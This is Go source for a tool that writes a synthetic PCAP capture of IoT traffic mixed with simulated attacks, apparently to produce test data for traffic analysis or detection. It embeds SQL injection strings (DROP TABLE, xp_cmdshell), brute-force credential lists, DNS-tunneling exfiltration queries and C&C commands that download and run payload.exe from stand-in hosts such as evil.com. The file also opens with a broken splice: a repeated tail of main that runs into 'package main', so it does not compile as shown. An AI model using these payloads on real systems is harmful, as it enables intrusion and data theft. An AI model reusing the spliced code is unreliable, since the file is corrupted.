// Run simulation for 30 seconds
	simulator.SimulateTraffic(30 * time.Second)
	
	fmt.Println("\nPCAP file 'network_simulation.pcap' generated successfully!")
	fmt.Println("This file contains both normal network traffic and simulated cyber attacks.")
	fmt.Println("Attack types included:")
	fmt.Println("  - Port scanning attacks")
	fmt.Println("  - Brute force authentication attempts") 
	fmt.Println("  - DDoS (SYN flood and UDP flood)")
	fmt.Println("  - DNS tunneling for data exfiltration")
	fmt.Println("  - SQL injection attempts")
	fmt.Println("  - Malware command & control communication")
	fmt.package main

import (
	"encoding/binary"
	"fmt"
	"log"
	"math/rand"
	"net"
	"os"
	"time"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
	"github.com/google/gopacket/pcapgo"
)

// Device represents a simulated device
type Device struct {
	ID       string
	IP       net.IP
	MAC      net.HardwareAddr
	DevType  string
}

// Endpoint represents a target endpoint
type Endpoint struct {
	IP   net.IP
	Port uint16
	Name string
}

// TrafficPattern defines communication patterns
type TrafficPattern struct {
	Protocol    string
	MinInterval time.Duration
	MaxInterval time.Duration
	PayloadSize int
}

// AttackPattern defines attack simulation patterns
type AttackPattern struct {
	Name        string
	Description string
	Pattern     TrafficPattern
	Behavior    func(*Simulator, Device, Endpoint) [][]byte
}

// Simulator manages the traffic simulation
type Simulator struct {
	devices       []Device
	endpoints     []Endpoint
	patterns      map[string]TrafficPattern
	attackPatterns map[string]AttackPattern
	pcapFile      *os.File
	pcapWriter    *pcapgo.Writer
}

func NewSimulator(filename string) (*Simulator, error) {
	file, err := os.Create(filename)
	if err != nil {
		return nil, fmt.Errorf("failed to create pcap file: %v", err)
	}

	writer := pcapgo.NewWriter(file)
	if err := writer.WriteFileHeader(65536, layers.LinkTypeEthernet); err != nil {
		file.Close()
		return nil, fmt.Errorf("failed to write pcap header: %v", err)
	}

	return &Simulator{
		pcapFile:       file,
		pcapWriter:     writer,
		patterns:       make(map[string]TrafficPattern),
		attackPatterns: make(map[string]AttackPattern),
	}, nil
}

func (s *Simulator) Close() error {
	return s.pcapFile.Close()
}

// GenerateDevices creates simulated IoT devices
func (s *Simulator) GenerateDevices(count int) {
	deviceTypes := []string{"sensor", "camera", "thermostat", "light", "door_lock", "router"}
	
	for i := 0; i < count; i++ {
		// Generate MAC address
		mac := make([]byte, 6)
		rand.Read(mac)
		mac[0] = (mac[0] | 2) & 0xfe // Set local bit, clear multicast bit

		// Generate IP in 192.168.1.x range
		ip := net.IPv4(192, 168, 1, byte(10+i))

		device := Device{
			ID:      fmt.Sprintf("device_%03d", i+1),
			IP:      ip,
			MAC:     net.HardwareAddr(mac),
			DevType: deviceTypes[rand.Intn(len(deviceTypes))],
		}
		
		s.devices = append(s.devices, device)
	}
}

// GenerateEndpoints creates target endpoints
func (s *Simulator) GenerateEndpoints() {
	endpoints := []struct {
		ip   string
		port uint16
		name string
	}{
		{"10.0.1.100", 80, "web_server"},
		{"10.0.1.101", 443, "https_server"},
		{"203.0.113.10", 8080, "cloud_api"},
		{"198.51.100.20", 1883, "mqtt_broker"},
		{"192.168.1.1", 53, "dns_server"},
		{"8.8.8.8", 53, "external_dns"},
		{"10.0.1.102", 22, "ssh_server"},
		{"192.168.1.200", 161, "snmp_server"},
		{"10.0.1.103", 21, "ftp_server"},
		{"10.0.1.104", 23, "telnet_server"},
		{"10.0.1.105", 3389, "rdp_server"},
		{"10.0.1.106", 445, "smb_server"},
	}

	for _, ep := range endpoints {
		s.endpoints = append(s.endpoints, Endpoint{
			IP:   net.ParseIP(ep.ip),
			Port: ep.port,
			Name: ep.name,
		})
	}
}

// SetupTrafficPatterns configures different communication patterns
func (s *Simulator) SetupTrafficPatterns() {
	s.patterns["sensor_data"] = TrafficPattern{
		Protocol:    "TCP",
		MinInterval: 5 * time.Second,
		MaxInterval: 30 * time.Second,
		PayloadSize: 64,
	}
	
	s.patterns["heartbeat"] = TrafficPattern{
		Protocol:    "UDP",
		MinInterval: 30 * time.Second,
		MaxInterval: 60 * time.Second,
		PayloadSize: 16,
	}
	
	s.patterns["firmware_update"] = TrafficPattern{
		Protocol:    "TCP",
		MinInterval: 1 * time.Hour,
		MaxInterval: 6 * time.Hour,
		PayloadSize: 1024,
	}
	
	s.patterns["dns_query"] = TrafficPattern{
		Protocol:    "UDP",
		MinInterval: 1 * time.Minute,
		MaxInterval: 10 * time.Minute,
		PayloadSize: 32,
	}
}

// SetupAttackPatterns configures cybersecurity attack simulations
func (s *Simulator) SetupAttackPatterns() {
	// Port Scanning Attack
	s.attackPatterns["port_scan"] = AttackPattern{
		Name:        "Port Scanning",
		Description: "TCP SYN scan across common ports",
		Pattern: TrafficPattern{
			Protocol:    "TCP",
			MinInterval: 10 * time.Millisecond,
			MaxInterval: 100 * time.Millisecond,
			PayloadSize: 0,
		},
		Behavior: s.generatePortScan,
	}

	// Brute Force Attack
	s.attackPatterns["brute_force"] = AttackPattern{
		Name:        "Brute Force Attack",
		Description: "Multiple login attempts with different credentials",
		Pattern: TrafficPattern{
			Protocol:    "TCP",
			MinInterval: 1 * time.Second,
			MaxInterval: 3 * time.Second,
			PayloadSize: 128,
		},
		Behavior: s.generateBruteForce,
	}

	// DDoS Attack
	s.attackPatterns["ddos"] = AttackPattern{
		Name:        "DDoS Attack",
		Description: "Distributed denial of service with high packet rate",
		Pattern: TrafficPattern{
			Protocol:    "TCP",
			MinInterval: 1 * time.Millisecond,
			MaxInterval: 10 * time.Millisecond,
			PayloadSize: 1024,
		},
		Behavior: s.generateDDoS,
	}

	// DNS Tunneling
	s.attackPatterns["dns_tunnel"] = AttackPattern{
		Name:        "DNS Tunneling",
		Description: "Data exfiltration through DNS queries",
		Pattern: TrafficPattern{
			Protocol:    "UDP",
			MinInterval: 500 * time.Millisecond,
			MaxInterval: 2 * time.Second,
			PayloadSize: 64,
		},
		Behavior: s.generateDNSTunnel,
	}

	// SQL Injection
	s.attackPatterns["sql_injection"] = AttackPattern{
		Name:        "SQL Injection",
		Description: "Web application attack with malicious SQL payloads",
		Pattern: TrafficPattern{
			Protocol:    "TCP",
			MinInterval: 2 * time.Second,
			MaxInterval: 5 * time.Second,
			PayloadSize: 256,
		},
		Behavior: s.generateSQLInjection,
	}

	// Malware C&C Communication
	s.attackPatterns["malware_cc"] = AttackPattern{
		Name:        "Malware C&C",
		Description: "Command and control communication",
		Pattern: TrafficPattern{
			Protocol:    "TCP",
			MinInterval: 30 * time.Second,
			MaxInterval: 300 * time.Second,
			PayloadSize: 128,
		},
		Behavior: s.generateMalwareCC,
	}
}

// CreatePacket generates a network packet
func (s *Simulator) CreatePacket(device Device, endpoint Endpoint, pattern TrafficPattern) ([]byte, error) {
	// Create Ethernet layer
	eth := &layers.Ethernet{
		SrcMAC:       device.MAC,
		DstMAC:       net.HardwareAddr{0x00, 0x50, 0x56, 0xc0, 0x00, 0x01}, // Default gateway MAC
		EthernetType: layers.EthernetTypeIPv4,
	}

	// Create IP layer
	ip := &layers.IPv4{
		Version:  4,
		IHL:      5,
		TTL:      64,
		Protocol: layers.IPProtocolTCP,
		SrcIP:    device.IP,
		DstIP:    endpoint.IP,
	}

	// Generate random ports for source
	srcPort := uint16(rand.Intn(65535-1024) + 1024)
	
	var transportLayer gopacket.SerializableLayer
	
	if pattern.Protocol == "TCP" {
		ip.Protocol = layers.IPProtocolTCP
		tcp := &layers.TCP{
			SrcPort: layers.TCPPort(srcPort),
			DstPort: layers.TCPPort(endpoint.Port),
			Seq:     rand.Uint32(),
			Ack:     rand.Uint32(),
			PSH:     true,
			ACK:     true,
			Window:  8192,
		}
		transportLayer = tcp
	} else {
		ip.Protocol = layers.IPProtocolUDP
		udp := &layers.UDP{
			SrcPort: layers.UDPPort(srcPort),
			DstPort: layers.UDPPort(endpoint.Port),
		}
		transportLayer = udp
	}

	// Create payload
	payload := make([]byte, pattern.PayloadSize)
	rand.Read(payload)
	
	// Add some realistic payload content based on device type
	switch device.DevType {
	case "sensor":
		payloadStr := fmt.Sprintf(`{"device_id":"%s","temperature":%.1f,"humidity":%.1f,"timestamp":%d}`,
			device.ID, 20.0+rand.Float64()*15.0, 30.0+rand.Float64()*40.0, time.Now().Unix())
		payload = []byte(payloadStr)
	case "camera":
		// Simulate JPEG header for camera data
		copy(payload[:4], []byte{0xFF, 0xD8, 0xFF, 0xE0})
	case "thermostat":
		payloadStr := fmt.Sprintf(`{"device":"%s","current_temp":%.1f,"target_temp":%.1f}`,
			device.ID, 18.0+rand.Float64()*10.0, 20.0+rand.Float64()*8.0)
		payload = []byte(payloadStr)
	}

	// Serialize packet
	buffer := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{
		FixLengths:       true,
		ComputeChecksums: true,
	}

	if err := gopacket.SerializeLayers(buffer, opts, eth, ip, transportLayer, gopacket.Payload(payload)); err != nil {
		return nil, fmt.Errorf("failed to serialize packet: %v", err)
	}

	return buffer.Bytes(), nil
}

// WritePacket writes a packet to the pcap file
func (s *Simulator) WritePacket(packetData []byte) error {
	ci := gopacket.CaptureInfo{
		Timestamp:     time.Now(),
		CaptureLength: len(packetData),
		Length:        len(packetData),
	}
	
	return s.pcapWriter.WritePacket(ci, packetData)
}

// Attack Pattern Generators

// generatePortScan simulates a port scanning attack
func (s *Simulator) generatePortScan(attacker Device, target Endpoint) [][]byte {
	var packets [][]byte
	commonPorts := []uint16{21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 1433, 3389, 5432, 8080}
	
	for _, port := range commonPorts {
		// Create SYN packet for port scan
		packet, err := s.createTCPPacket(attacker, target.IP, port, true, false, false, []byte{})
		if err == nil {
			packets = append(packets, packet)
		}
	}
	return packets
}

// generateBruteForce simulates a brute force attack
func (s *Simulator) generateBruteForce(attacker Device, target Endpoint) [][]byte {
	var packets [][]byte
	usernames := []string{"admin", "root", "user", "administrator", "guest", "test"}
	passwords := []string{"password", "123456", "admin", "root", "password123", "qwerty"}
	
	for i := 0; i < 10; i++ {
		username := usernames[rand.Intn(len(usernames))]
		password := passwords[rand.Intn(len(passwords))]
		
		var payload []byte
		switch target.Port {
		case 22: // SSH
			payload = []byte(fmt.Sprintf("SSH-2.0-OpenSSH_7.4\r\nuser:%s\r\npass:%s\r\n", username, password))
		case 21: // FTP
			payload = []byte(fmt.Sprintf("USER %s\r\nPASS %s\r\n", username, password))
		case 23: // Telnet
			payload = []byte(fmt.Sprintf("login: %s\r\nPassword: %s\r\n", username, password))
		default: // HTTP Basic Auth
			auth := fmt.Sprintf("%s:%s", username, password)
			payload = []byte(fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\nAuthorization: Basic %s\r\n\r\n", 
				target.IP.String(), auth))
		}
		
		packet, err := s.createTCPPacket(attacker, target.IP, target.Port, false, true, true, payload)
		if err == nil {
			packets = append(packets, packet)
		}
	}
	return packets
}

// generateDDoS simulates a DDoS attack
func (s *Simulator) generateDDoS(attacker Device, target Endpoint) [][]byte {
	var packets [][]byte
	
	// Generate multiple packets with high frequency
	for i := 0; i < 50; i++ {
		// SYN flood
		packet, err := s.createTCPPacket(attacker, target.IP, target.Port, true, false, false, []byte{})
		if err == nil {
			packets = append(packets, packet)
		}
		
		// UDP flood
		if i%3 == 0 {
			payload := make([]byte, 1024)
			rand.Read(payload)
			packet, err := s.createUDPPacket(attacker, target.IP, target.Port, payload)
			if err == nil {
				packets = append(packets, packet)
			}
		}
	}
	return packets
}

// generateDNSTunnel simulates DNS tunneling for data exfiltration
func (s *Simulator) generateDNSTunnel(attacker Device, target Endpoint) [][]byte {
	var packets [][]byte
	
	// Simulate data being exfiltrated through DNS queries
	data := []string{
		"sensitive-data-chunk1",
		"user-credentials-dump",
		"internal-network-scan",
		"confidential-documents",
		"database-export-part1",
	}
	
	for _, chunk := range data {
		// Encode data in subdomain
		encodedData := fmt.Sprintf("%x", chunk)
		if len(encodedData) > 60 {
			encodedData = encodedData[:60]
		}
		
		query := fmt.Sprintf("%s.malicious-domain.com", encodedData)
		payload := s.createDNSQuery(query)
		
		packet, err := s.createUDPPacket(attacker, target.IP, 53, payload)
		if err == nil {
			packets = append(packets, packet)
		}
	}
	return packets
}

// generateSQLInjection simulates SQL injection attacks
func (s *Simulator) generateSQLInjection(attacker Device, target Endpoint) [][]byte {
	var packets [][]byte
	
	sqlPayloads := []string{
		"' OR '1'='1",
		"'; DROP TABLE users; --",
		"' UNION SELECT * FROM passwords --",
		"admin'--",
		"' OR 1=1 #",
		"'; EXEC xp_cmdshell('dir'); --",
	}
	
	for _, sqlPayload := range sqlPayloads {
		httpPayload := fmt.Sprintf(
			"POST /login HTTP/1.1\r\n"+
				"Host: %s\r\n"+
				"Content-Type: application/x-www-form-urlencoded\r\n"+
				"Content-Length: %d\r\n\r\n"+
				"username=%s&password=test",
			target.IP.String(), len(sqlPayload)+20, sqlPayload)
		
		packet, err := s.createTCPPacket(attacker, target.IP, target.Port, false, true, true, []byte(httpPayload))
		if err == nil {
			packets = append(packets, packet)
		}
	}
	return packets
}

// generateMalwareCC simulates malware command and control communication
func (s *Simulator) generateMalwareCC(attacker Device, target Endpoint) [][]byte {
	var packets [][]byte
	
	// Simulate C&C communication patterns
	commands := []string{
		`{"cmd":"heartbeat","id":"bot_001","timestamp":1234567890}`,
		`{"cmd":"download","url":"http://malicious.com/payload.exe"}`,
		`{"cmd":"execute","binary":"payload.exe","args":"--silent"}`,
		`{"cmd":"upload","file":"collected_data.zip","size":1024000}`,
		`{"cmd":"update","version":"2.1","download_url":"http://evil.com/update"}`,
	}
	
	for _, cmd := range commands {
		// Encrypt/obfuscate the payload (simple XOR for simulation)
		encrypted := make([]byte, len(cmd))
		for i, b := range []byte(cmd) {
			encrypted[i] = b ^ 0xAA
		}
		
		packet, err := s.createTCPPacket(attacker, target.IP, target.Port, false, true, true, encrypted)
		if err == nil {
			packets = append(packets, packet)
		}
	}
	return packets
}

// Helper functions for packet creation

func (s *Simulator) createTCPPacket(device Device, targetIP net.IP, targetPort uint16, syn, ack, psh bool, payload []byte) ([]byte, error) {
	eth := &layers.Ethernet{
		SrcMAC:       device.MAC,
		DstMAC:       net.HardwareAddr{0x00, 0x50, 0x56, 0xc0, 0x00, 0x01},
		EthernetType: layers.EthernetTypeIPv4,
	}

	ip := &layers.IPv4{
		Version:  4,
		IHL:      5,
		TTL:      64,
		Protocol: layers.IPProtocolTCP,
		SrcIP:    device.IP,
		DstIP:    targetIP,
	}

	tcp := &layers.TCP{
		SrcPort: layers.TCPPort(rand.Intn(65535-1024) + 1024),
		DstPort: layers.TCPPort(targetPort),
		Seq:     rand.Uint32(),
		SYN:     syn,
		ACK:     ack,
		PSH:     psh,
		Window:  8192,
	}

	if ack {
		tcp.Ack = rand.Uint32()
	}

	buffer := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{
		FixLengths:       true,
		ComputeChecksums: true,
	}

	if err := gopacket.SerializeLayers(buffer, opts, eth, ip, tcp, gopacket.Payload(payload)); err != nil {
		return nil, err
	}

	return buffer.Bytes(), nil
}

func (s *Simulator) createUDPPacket(device Device, targetIP net.IP, targetPort uint16, payload []byte) ([]byte, error) {
	eth := &layers.Ethernet{
		SrcMAC:       device.MAC,
		DstMAC:       net.HardwareAddr{0x00, 0x50, 0x56, 0xc0, 0x00, 0x01},
		EthernetType: layers.EthernetTypeIPv4,
	}

	ip := &layers.IPv4{
		Version:  4,
		IHL:      5,
		TTL:      64,
		Protocol: layers.IPProtocolUDP,
		SrcIP:    device.IP,
		DstIP:    targetIP,
	}

	udp := &layers.UDP{
		SrcPort: layers.UDPPort(rand.Intn(65535-1024) + 1024),
		DstPort: layers.UDPPort(targetPort),
	}

	buffer := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{
		FixLengths:       true,
		ComputeChecksums: true,
	}

	if err := gopacket.SerializeLayers(buffer, opts, eth, ip, udp, gopacket.Payload(payload)); err != nil {
		return nil, err
	}

	return buffer.Bytes(), nil
}

func (s *Simulator) createDNSQuery(domain string) []byte {
	// Simple DNS query structure (simplified for simulation)
	query := fmt.Sprintf("\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00%s\x00\x00\x01\x00\x01", domain)
	return []byte(query)
}

// SimulateTraffic runs the traffic simulation
func (s *Simulator) SimulateTraffic(duration time.Duration) {
	fmt.Printf("Starting traffic simulation for %v with %d devices and %d endpoints\n", 
		duration, len(s.devices), len(s.endpoints))

	endTime := time.Now().Add(duration)
	packetCount := 0

	for time.Now().Before(endTime) {
		// 70% normal traffic, 30% attack traffic
		if rand.Float32() < 0.7 {
			// Normal traffic
			device := s.devices[rand.Intn(len(s.devices))]
			endpoint := s.endpoints[rand.Intn(len(s.endpoints))]
			
			var patternName string
			switch {
			case endpoint.Port == 53:
				patternName = "dns_query"
			case endpoint.Port == 1883:
				patternName = "heartbeat"
			case device.DevType == "sensor":
				patternName = "sensor_data"
			default:
				patterns := []string{"sensor_data", "heartbeat"}
				patternName = patterns[rand.Intn(len(patterns))]
			}
			
			pattern := s.patterns[patternName]
			
			packetData, err := s.CreatePacket(device, endpoint, pattern)
			if err != nil {
				log.Printf("Error creating packet: %v", err)
				continue
			}
			
			if err := s.WritePacket(packetData); err != nil {
				log.Printf("Error writing packet: %v", err)
				continue
			}
			
			packetCount++
			delay := time.Duration(rand.Int63n(int64(pattern.MaxInterval-pattern.MinInterval))) + pattern.MinInterval
			time.Sleep(delay / 100)
		} else {
			// Attack traffic
			s.simulateAttack()
			packetCount += 10 // Attacks generate multiple packets
		}
	}
	
	fmt.Printf("Simulation completed. Generated approximately %d packets.\n", packetCount)
}

// simulateAttack generates attack traffic
func (s *Simulator) simulateAttack() {
	attackNames := []string{"port_scan", "brute_force", "ddos", "dns_tunnel", "sql_injection", "malware_cc"}
	attackName := attackNames[rand.Intn(len(attackNames))]
	attack := s.attackPatterns[attackName]
	
	// Select attacker (could be external or compromised internal device)
	var attacker Device
	if rand.Float32() < 0.3 {
		// External attacker
		attacker = Device{
			ID:      "external_attacker",
			IP:      net.IPv4(byte(rand.Intn(223)+1), byte(rand.Intn(255)), byte(rand.Intn(255)), byte(rand.Intn(254)+1)),
			MAC:     net.HardwareAddr{0x00, 0x0C, 0x29, byte(rand.Intn(255)), byte(rand.Intn(255)), byte(rand.Intn(255))},
			DevType: "attacker",
		}
	} else {
		// Compromised internal device
		attacker = s.devices[rand.Intn(len(s.devices))]
	}
	
	// Select target
	target := s.endpoints[rand.Intn(len(s.endpoints))]
	
	// Filter targets based on attack type
	switch attackName {
	case "dns_tunnel":
		// DNS attacks target DNS servers
		for _, ep := range s.endpoints {
			if ep.Port == 53 {
				target = ep
				break
			}
		}
	case "sql_injection":
		// SQL injection targets web servers
		for _, ep := range s.endpoints {
			if ep.Port == 80 || ep.Port == 443 || ep.Port == 8080 {
				target = ep
				break
			}
		}
	case "brute_force":
		// Brute force targets authentication services
		authPorts := []uint16{22, 21, 23, 3389}
		for _, ep := range s.endpoints {
			for _, port := range authPorts {
				if ep.Port == port {
					target = ep
					break
				}
			}
		}
	}
	
	// Generate attack packets
	packets := attack.Behavior(s, attacker, target)
	
	// Write attack packets to pcap
	for _, packetData := range packets {
		if err := s.WritePacket(packetData); err != nil {
			log.Printf("Error writing attack packet: %v", err)
		}
	}
	
	fmt.Printf("Generated %s attack from %s to %s:%d (%d packets)\n", 
		attack.Name, attacker.IP, target.IP, target.Port, len(packets))
}

func main() {
	rand.Seed(time.Now().UnixNano())
	
	// Create simulator
	simulator, err := NewSimulator("network_simulation.pcap")
	if err != nil {
		log.Fatal(err)
	}
	defer simulator.Close()
	
	// Setup simulation
	simulator.GenerateDevices(20)  // Create 20 devices
	simulator.GenerateEndpoints()
	simulator.SetupTrafficPatterns()
	simulator.SetupAttackPatterns()  // Setup attack patterns
	
	// Print simulation info
	fmt.Println("Generated devices:")
	for _, device := range simulator.devices {
		fmt.Printf("  %s (%s) - IP: %s, MAC: %s\n", 
			device.ID, device.DevType, device.IP, device.MAC)
	}
	
	fmt.Println("\nTarget endpoints:")
	for _, endpoint := range simulator.endpoints {
		fmt.Printf("  %s - %s:%d\n", endpoint.Name, endpoint.IP, endpoint.Port)
	}
	
	fmt.Println("\nConfigured attack patterns:")
	for name, attack := range simulator.attackPatterns {
		fmt.Printf("  %s: %s\n", name, attack.Description)
	}
	
	// Run simulation for 30 seconds
	simulator.SimulateTraffic(30 * time.Second)
	
	fmt.Println("PCAP file 'network_simulation.pcap' generated successfully!")
	fmt.Println("You can analyze it with: wireshark network_simulation.pcap")
}
